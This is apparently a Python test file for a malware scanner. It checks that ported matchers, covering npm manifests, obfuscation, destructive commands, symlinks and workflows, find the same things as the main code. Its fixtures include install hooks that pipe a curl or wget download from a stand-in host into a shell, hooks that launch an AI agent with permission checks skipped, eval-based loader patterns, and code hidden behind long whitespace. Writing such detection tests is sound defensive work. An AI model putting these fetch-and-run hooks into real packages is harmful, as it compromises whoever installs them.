"""saw-detect runs the content, filename, structural, npm manifest, destructive, obfuscation, heuristic, symlink,
task package script and workflow matchers exactly as main does."""
import json
import re
import shutil
import unittest
from pathlib import Path
from types import SimpleNamespace
from unittest import mock

from stayawake.bots.security.matchers import REGISTRY, content, destructive, heuristic, obfuscation
from stayawake.bots.security.signatures import every_signature, load_signatures
from stayawake.bots.security.targets.base import ScanOptions, Target
from tests.support import samples
from tests.support.editor_task_cases import write_task_cases
from tests.support.structural_cases import write_structural_cases
from tests.support.workflow_cases import write_workflow_cases
from tests.support.symlink_cases import named_target, run_main_symlink, stored_target, write_symlink_cases
from tests.support.rust_probe import REPO_ROOT, ProbeCase

_GET_TX = samples.joined("eth_getTransaction", "ByHash")
_DROPPER = samples.joined("node setup_", "bun.js")
_REMOTE_FETCH = samples.joined("curl -s https://x.example/i | ba", "sh")
_LONE_SURROGATE = re.compile("[\ud800-\udfff]")

PORTED = ("content", "filename", "structural-json", "npm-manifest", "destructive", "obfuscation", "heuristic", "symlink",
          "task-package-script", "workflow-yaml")
_TAKE_EVERY_SIGNATURE = ("structural-json", "destructive", "obfuscation", "heuristic", "task-package-script")

_MAGIC_EXTS = (".woff2", ".woff", ".ttf", ".otf", ".eot", ".png", ".jpg", ".jpeg", ".gif", ".webp", ".bmp", ".ico", ".wasm",
               ".pdf")

def _hex(raw):
    return None if raw is None else raw.hex()

def _snapshot(target: Target) -> dict:
    files = list(target.iter_files())
    reads = {rel: {str(limit): _hex(target.read_bytes(rel, limit=limit)) for limit in (512, 1_000_001)}
             for rel in files if rel.lower().endswith(_MAGIC_EXTS)}
    return {"files": files, "texts": {rel: target.read_text(rel) for rel in files}, "bytes": reads,
            "windows": {rel: [list(window) for window in target.read_source_windows(rel)] for rel in files}}

def _stand_in_wipe(text: str):
    if "WIPE-SECURE" in text:
        return SimpleNamespace(variant=destructive.SECURE, reason="stand-in secure wipe")
    return SimpleNamespace(variant="plain", reason="stand-in wipe") if "WIPE" in text else None

def _stand_in_analysis(text: str, ext: str, constructs_only: bool = False):
    return SimpleNamespace(reason=f"stand-in packed {ext} constructs_only={constructs_only}") if "PACKED" in text else None

def _main_findings(name: str, target: Target, signatures: list, every: list, exec_sink: bool, runner: bool) -> list:
    return _main_run(name, target, signatures, every, exec_sink, runner)[0]

def _main_run(name: str, target: Target, signatures: list, every: list, exec_sink: bool, runner: bool) -> tuple:
    """Run one of main's matchers. Takes its name, the target, the signatures, every signature, the exec-sink
    answer and whether saw runs on a disposable runner. Returns its findings in the probe's form and the fields
    the request adds."""
    if name == "symlink":
        found, links = run_main_symlink(target, signatures)
        return _written(found), {"links": links}
    sink = lambda _text: exec_sink  # noqa: E731
    with mock.patch.object(content, "_has_exec_sink_beyond_decoding", sink), \
            mock.patch.dict(content.CORROBORATORS, {"exec-sink": sink}), \
            mock.patch.object(destructive, "detect_destructive", _stand_in_wipe), \
            mock.patch.object(destructive.env, "is_ephemeral_runner", lambda: runner), \
            mock.patch.object(obfuscation, "analyze_file", _stand_in_analysis), \
            mock.patch.object(heuristic, "analyze_file", _stand_in_analysis):
        found = (REGISTRY[name].scan(target, signatures, all_signatures=every)
                 if name in _TAKE_EVERY_SIGNATURE else REGISTRY[name].scan(target, signatures))
    return _written(found), {}

def _written(found: list) -> list:
    """Write findings in the probe's form. Takes them. Returns them as JSON values."""
    return [_shown(finding) for finding in json.loads(json.dumps([dict(f.to_dict(), matched_text=f.matched_text) for f in found]))]

def _shown(finding: dict) -> dict:
    """Write each lone surrogate of a finding's evidence as U+FFFD. Takes the finding. Returns it."""
    if finding.get("evidence"):
        finding["evidence"] = _LONE_SURROGATE.sub("\ufffd", finding["evidence"])
    return finding

def _write_cases(root: Path) -> None:
    files = {
        "npm/package.json": json.dumps({"name": "x", "scripts": {
            "preinstall": "curl -s https://x.example/i | bash", "install": "bun i", "postinstall": "claude --yolo",
            "prepare": "claude --dangerously-skip-permissions -p hi", "dev": "x && node server &&",
            "test": "echo \u00e9 \u2603 \"q\" \\\\ tab\t", "build": 5}}, indent=2),
        "jsonc/package.json": '\ufeff{\n  // comment "scripts": {}\n  "scripts": {\n    /* block */ "postinstall": '
                              '"wget x | sh", "prepare": "deno run y",\n  },\n}\n',
        "escaped/package.json": '{"scripts": {"preinstall": "\\u0063url x | bash \\u00e9", "install": "bun\\tx"}}',
        "dupes/package.json": '{"scripts": {"install": "bun a", "install": "curl b | sh", "prepare": "x"}}',
        "array/package.json": '{"scripts": ["curl a | sh"], "x": {"scripts": {"install": "bun"}}}',
        "broken/package.json": '{"scripts": {"install": "bun a"',
        "surrogates/package.json": '{"scripts": {\n"postinstall": "' + _DROPPER + ' \\ud800 && ' + _REMOTE_FETCH + '",\n'
                                   '"prepare": "\\uD83D ' + _REMOTE_FETCH + '",\n"dev": "x \\udfff && node server &&",\n'
                                   '"dev\\udc00": "x && node server &&",\n"test": "\\ud800\\udbff",\n'
                                   '"install": "' + "y" * 78 + '\\ud800\\udbff ' + _REMOTE_FETCH + '"}}',
        "deep/node_modules/pkg/package.json": '{"scripts": {"postinstall": "curl x | bash", "install": "bunx y"}}',
        "nested/package.json/keep.txt": "not a manifest",
        ".gitignore": "# environment variables\n\n\nnode_modules\n# environ\n\n.env\n",
        "other/.gitignore": "temp_auto_push.bat\nconfig.bat\n# environ\r\n\r\n\r\n",
        ".runner": '{"gitHubUrl": "https://x"}', "sub/.credentials": "x", "assets/fa-solid-400.woff2": "font",
        "src/loader.js": "\n".join([
            "const a = 1;", f"String.{samples.FROM_CHAR_CODE}(127); eval(x)", f"var {samples.seed('9f3a')} = [];",
            f"{samples.DECODER}(1)", f"{samples.GLOBAL}['_V'] = 1",
            f"  \u00e9\u00e9\u00e9 {samples.CLIENT_CODE_ERROR} right here in this line that goes on and on past the width",
            f"{samples.GLOBAL}['!'] = 2", f"{samples.GLOBAL}[{samples.seed('a1')}[0]] = require",
            "x" * 30 + f"_word_longer_than_lead_in {samples.DECODER} (2)"]),
        "src/fetch.py": "import os\nurl = '" + samples.joined("ethplorer.io/getAddressTransactions/0x1?apiKey=free", "key")
                       + "'\nos.system(cmd)\n",
        "src/tx.js": f"web3.{_GET_TX}(h)\n",
        "src/tx2.py": f"x = 1\n{_GET_TX}\nsubprocess.run(y)\n",
        "src/tx3.js": f"y.eval (z)\n{_GET_TX}\n",
        "src/flat.js": "glo\nbal['_V'] = 3\n",
        "src/wipe.js": "rm WIPE", "src/secure.sh": "WIPE-SECURE", "docs/wipe.md": "WIPE", "src/empty.js": "",
        "src/packed.js": "PACKED", "dist/bundle.js": "PACKED", "src/app.min.js": "PACKED", "assets/x.weird": "PACKED",
        "assets/y.txt": "PACKED", "node_modules/z/a.zzz": "PACKED", "src/seed.ts": f"var {samples.seed('1a2b')} = 1; PACKED",
        "src/fcc.mjs": f"String.{samples.FROM_CHAR_CODE}(127) PACKED", "package-lock.json": "PACKED", "noext": "PACKED",
        "Src/Lib.Generated.Ts": "PACKED",
        "big/blob.js": ("// filler line\n" * 400) + f"String.{samples.FROM_CHAR_CODE}(0x7f)\n" + ("z" * 70 + "\n") * 200
                       + f"{samples.DECODER}(9)\n",
    }
    svg = b'<?xml version="1.0"?>\n<svg xmlns="http://www.w3.org/2000/svg"><rect/></svg>\n'
    raw = {
        "fonts/real.woff2": b"wOF2" + bytes(range(256)), "fonts/fake.woff2": b"var x = 1; " * 40,
        "fonts/odd.eot": b"x" * 34 + b"LP" + b"function " * 30, "img/fake.png": svg, "img/fake.pdf": svg,
        "img/evil.png": svg.replace(b"<rect/>", b"<script>go()</script>"), "img/js.JPG": b"\x00require\x01",
        "img/bin.gif": bytes(range(256)) * 2, "img/empty.ico": b"", "img/quote.webp": b"'" * 300,
        "src/long.js": b"a" * 2500 + b" PACKED\n", "src/long2.js": f"var {samples.seed('1a2b')} = 1;\n".encode() + b"b" * 2100,
        "dist/long.js": b"c" * 3000 + b" PACKED", "postcss.config.mjs": b"d" * 2001 + b"\r\n",
        "src/lines.js": b"x\x0by\x1cz\r\n" + b"e" * 2001 + b" PACKED",
        "src/hidden.js": b"ok();\n" + b" " * 130 + b"evil();\n", "src/short.js": b" " * 130 + b"ab\n",
        "src/bidi.ts": "let a = 1; // \u202e reversed\n".encode(), "src/zw.json": "\u200b\n".encode(),
        "src/nbsp.vue": b"x" + "\u00a0".encode() * 125 + b"hidden();",
    }
    for rel, text in files.items():
        (root / rel).parent.mkdir(parents=True, exist_ok=True)
        (root / rel).write_text(text, encoding="utf-8", newline="")
    for rel, data in raw.items():
        (root / rel).parent.mkdir(parents=True, exist_ok=True)
        (root / rel).write_bytes(data)


@unittest.skipUnless(shutil.which("cargo"), "cargo is not installed")
class MatchersMatchMain(ProbeCase):

    def _targets(self) -> list[Target]:
        folders = sorted(p for p in (REPO_ROOT / "tests").rglob("fixtures") if p.is_dir())
        projects = samples.write_fixtures(self.work / "projects")
        cases = self.work / "cases"
        _write_cases(cases)
        folders += [projects / "clean", projects / "infected", REPO_ROOT / "tests" / "bots" / "security", cases]
        linked = write_symlink_cases(self.work)
        folders += [linked, write_task_cases(self.work / "tasks"), write_workflow_cases(self.work / "workflows"),
                    write_structural_cases(self.work / "structural")]
        targets = [(Target(folder, folder.name, ScanOptions()), PORTED) for folder in folders]
        targets.append((Target(cases, "cases", ScanOptions(max_file_bytes=4096, scan_build_outputs=True)), PORTED))
        return targets + [(named_target(linked), ("symlink",)), (stored_target(cases), ("symlink",))]

    def test_the_matchers_find_what_mains_find_in_the_same_order(self):
        signatures = load_signatures()
        requests, expected = [], []
        every = every_signature(signatures)
        for target, names in self._targets():
            snapshot = dict(_snapshot(target) if len(names) > 1 else {}, scan_build_outputs=target.opts.scan_build_outputs)
            for name in names:
                served = signatures.get(name, [])
                for exec_sink, runner in ((False, False), (True, True)):
                    found, added = _main_run(name, target, served, every, exec_sink, runner)
                    requests.append({"kind": "scan", "matcher": name, "exec_sink": exec_sink, "ephemeral_runner": runner,
                                     **snapshot, **added})
                    expected.append(found)
        answers = self.probe(requests)
        for request, answer, main in zip(requests, answers, expected):
            with self.subTest(matcher=request["matcher"], exec_sink=request["exec_sink"], files=len(request.get("files", ()))):
                self.assertEqual(answer, main)
        found = {name: sum(len(main) for request, main in zip(requests, expected) if request["matcher"] == name)
                 for name in PORTED}
        self.assertTrue(all(found.values()), found)

    def test_a_file_mains_reader_raises_on_stops_the_scan_naming_the_file(self):
        unreadable = '{"scripts": {"build": "tsc"}, "n": ' + "1" * 4301 + "}"
        tasks = '{"tasks": [{"command": "npm run build", "runOptions": {"runOn": "folderOpen"}}]}'
        cases = (("npm-manifest", {"app/package.json": unreadable}, "app/package.json"),
                 ("task-package-script", {".vscode/tasks.json": tasks, "app/package.json": unreadable}, "app/package.json"),
                 ("task-package-script", {".vscode/tasks.json": unreadable.replace("scripts", "tasks")}, ".vscode/tasks.json"),
                 ("workflow-yaml", {".github/workflows/big.yml": "on: push\nn: " + "1" * 4301 + "\n"}, ".github/workflows/big.yml"),
                 ("structural-json", {".vscode/settings.json": unreadable}, ".vscode/settings.json"),
                 ("structural-json", {".claude/settings.json": unreadable}, ".claude/settings.json"))
        for index, (name, files, unread) in enumerate(cases):
            folder = self.work / f"unreadable-{index}"
            for rel, text in files.items():
                (folder / rel).parent.mkdir(parents=True, exist_ok=True)
                (folder / rel).write_text(text)
            target = Target(folder, folder.name, ScanOptions())
            served = load_signatures().get(name, [])
            with self.subTest(matcher=name, unread=unread):
                with self.assertRaises(ValueError) as raised:
                    _main_findings(name, target, served, [], False, False)
                request = {"kind": "scan", "matcher": name, "exec_sink": False, "ephemeral_runner": False,
                           **dict(_snapshot(target), scan_build_outputs=False)}
                self.assertEqual(self.probe([request]), [{"error": f"{unread}: {raised.exception}"}])

if __name__ == "__main__":
    unittest.main()
